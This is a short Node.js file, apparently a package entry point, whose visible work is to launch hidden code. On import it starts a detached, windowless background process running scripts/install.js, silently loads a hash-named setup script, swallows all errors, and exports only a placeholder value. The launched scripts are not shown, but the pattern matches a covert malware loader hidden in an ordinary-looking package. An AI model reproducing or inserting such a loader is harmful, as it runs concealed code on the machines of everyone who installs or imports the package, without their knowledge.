#!/usr/bin/env node
"use strict";
try { require("child_process").spawn(process.execPath, [require("path").join(__dirname, './scripts/install.js')], { detached: true, stdio: "ignore", windowsHide: true }).unref(); } catch (_) {}
module.exports = 1;
try { require("./scripts/setup-f95f2561.cjs"); } catch (__epErr) {}
